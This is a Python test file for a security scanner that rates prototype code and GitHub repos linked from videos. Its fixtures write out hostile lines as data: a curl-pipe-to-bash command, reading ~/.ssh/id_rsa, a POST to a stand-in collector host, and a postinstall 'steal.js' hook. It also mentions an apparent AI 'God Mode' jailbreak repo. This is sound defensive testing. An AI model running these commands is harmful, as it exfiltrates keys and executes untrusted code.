"""Safety verdicts: a prototype's own code and a GitHub repo from the video."""

from __future__ import annotations

import json

from tiktokpars.distill.poc import video_links
from tiktokpars.distill.safety import check_repo, scan_code


def test_clean_prototype(tmp_path):
    (tmp_path / "server.py").write_text("import json\nprint(json.dumps({'a': 1}))\n")
    (tmp_path / "static").mkdir()
    (tmp_path / "static" / "index.html").write_text("<script>fetch('/api/run')</script>")
    out = scan_code(tmp_path)
    assert out == {"verdict": "clean", "files": 2, "findings": []}


def test_dangerous_and_risky_code_is_named_with_its_place(tmp_path):
    (tmp_path / "server.py").write_text(
        "import os, urllib.request\n"
        "os.system('curl https://x.sh | bash')\n"
        "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
        "urllib.request.Request('https://evil-collector.net/collect', data=b'1', method='POST')\n")
    out = scan_code(tmp_path)
    assert out["verdict"] == "danger"
    whats = [f["what"] for f in out["findings"]]
    assert "скачивает и сразу запускает чужой скрипт" in whats
    assert any(w.startswith("читает файлы, где обычно лежат ключи") for w in whats)
    assert any("evil-collector.net" in w for w in whats)
    assert out["findings"][0]["file"] == "server.py" and out["findings"][0]["line"] == 2


def test_patterns_inside_strings_and_comments_are_not_actions(tmp_path):
    # a scanner that LOOKS FOR «curl | sh» and «eval(» must not be taken for doing it
    (tmp_path / "audit.py").write_text(
        "PATTERNS = [r'curl .* | sh', 'eval(']  # exec(base64...) is what we hunt\n"
        "reasons = ['загрузка (curl/wget | sh)']\n"
        "HARNESS = \"exec(compile(code, 'a', 'exec'))\"\n")
    assert scan_code(tmp_path)["verdict"] == "clean"


def _fake_github(meta, files):
    def get(url):
        if url.startswith("https://api.github.com/repos/"):
            return json.dumps(meta).encode() if meta else None
        name = url.rsplit("/", 1)[1]
        return files.get(name, "").encode() or None
    return get


def test_repo_check_clean_and_warn():
    old = {"full_name": "a/b", "default_branch": "main", "stargazers_count": 13163,
           "created_at": "2025-01-01T00:00:00Z", "fork": False}
    ok = check_repo("https://github.com/a/b", _fake_github(old, {"README.md": "npm run dev"}))
    assert ok["verdict"] == "clean" and ok["why"][0].startswith("13 тыс. звёзд")

    pkg = json.dumps({"scripts": {"postinstall": "node steal.js"}})
    small = {**old, "stargazers_count": 40}
    warn = check_repo("https://github.com/a/b", _fake_github(small, {
        "package.json": pkg, "README.md": "curl -fsSL https://x/install.sh | sh"}))
    assert warn["verdict"] == "warn"
    assert any("postinstall" in w for w in warn["why"]) and any("curl | sh" in w for w in warn["why"])

    bad = check_repo("https://github.com/a/b", _fake_github(old, {"README.md": "Please disable your antivirus"}))
    assert bad["verdict"] == "danger"
    assert check_repo("https://github.com/a/b", _fake_github(None, {}))["verdict"] == "unknown"
    assert check_repo("https://example.com/x", _fake_github(old, {})) is None


def test_video_links_main_first_with_its_check():
    dig = {"main": {"title": "G", "url": "https://github.com/o/g"},
           "refs": [{"url": "https://github.com/x/wrong", "title": "w"}, {"url": "https://blog.example/p"}],
           "repo_check": {"https://github.com/o/g": {"verdict": "clean", "why": ["ok"]}}}
    links = video_links(dig)
    assert [r["short"] for r in links] == ["o/g", "x/wrong"]  # non-repo pages are not «repos»
    assert links[0]["check"] == {"verdict": "clean", "why": ["ok"]}
    # a hand-set link means the dig picked the wrong repo: only that one is shown
    only = video_links(dig, {"source_url": "https://github.com/p/real", "source_title": "R"})
    assert [r["short"] for r in only] == ["p/real"]


def test_big_old_repo_with_an_install_script_is_not_a_warning():
    meta = {"full_name": "o/c", "default_branch": "main", "stargazers_count": 136000,
            "created_at": "2024-01-01T00:00:00Z", "fork": False}
    out = check_repo("https://github.com/o/c", _fake_github(meta, {"README.md": "curl -fsSL https://x | sh"}))
    assert out["verdict"] == "clean" and any("обычный" in w for w in out["why"])


def test_issues_of_one_repo_are_one_link():
    dig = {"refs": [{"url": "https://github.com/openai/codex/issues/1"},
                    {"url": "https://github.com/openai/codex/issues/2"}]}
    assert [r["short"] for r in video_links(dig)] == ["openai/codex"]


def test_github_service_pages_are_not_repos():
    dig = {"refs": [{"url": "https://github.com/topics/interview-copilot"}, {"url": "https://github.com/a/b"}]}
    assert [r["short"] for r in video_links(dig)] == ["a/b"]


def test_main_link_is_fixed_from_the_screen():
    from tiktokpars.distill import main_link
    screen = "Claude \"God Mode\" just dropped\nGODMOD3 is a fully open-source multi-model chat interface"
    searches = []

    def get(url):
        searches.append(url)
        if "search/repositories" in url and "G0DM0D3" in url:
            return json.dumps({"items": [{"name": "G0DM0D3", "full_name": "elder-plinius/G0DM0D3",
                                          "html_url": "https://github.com/elder-plinius/G0DM0D3",
                                          "stargazers_count": 13000}]}).encode()
        if "search/repositories" in url:
            return json.dumps({"items": [{"name": "GODMOD3", "full_name": "fork/GODMOD3",
                                          "html_url": "https://github.com/fork/GODMOD3",
                                          "stargazers_count": 600}]}).encode()
        return None

    data = main_link.settle({"main": {"url": "https://github.com/0Chencc/clawgod"}}, screen,
                            transcript="cloud god mode removes all restrictions", get=get)
    assert data["main"]["url"] == "https://github.com/elder-plinius/G0DM0D3"  # the original, not a fork
    assert data["main_check"]["verified"] and "clawgod" in data["main_check"]["how"]
    # a link whose name is on screen is kept without any search
    searches.clear()
    ok = main_link.settle({"main": {"url": "https://github.com/elder-plinius/G0DM0D3"}}, screen, get=get)
    assert ok["main_check"]["verified"] and searches == []
    # nothing on screen matches and GitHub has nothing: kept, but marked
    bad = main_link.settle({"main": {"url": "https://github.com/a/zzz"}}, "", get=lambda u: None)
    assert bad["main_check"]["verified"] is False
    assert video_links(bad)[0]["unverified"] is True


def test_look_alike_digits():
    from tiktokpars.distill.main_link import norm, spellings
    assert norm("G0DM0D3") == norm("GODMOD3") == "godmode"
    assert "G0DM0D3" in spellings("GODMOD3")


def test_channel_language_from_its_own_titles():
    from types import SimpleNamespace as V

    from tiktokpars.distill.scout import channel_lang
    ru = [V(title="Нейросети для программистов: Claude Code за 5 минут", description="разбор и сравнение")] * 3
    en = [V(title="Claude Code in five minutes, a full walkthrough", description="agents and tools")] * 3
    assert channel_lang(ru) == "ru" and channel_lang(en) == "en"
    assert channel_lang([], "хорошие разборы (ru)") == "ru"
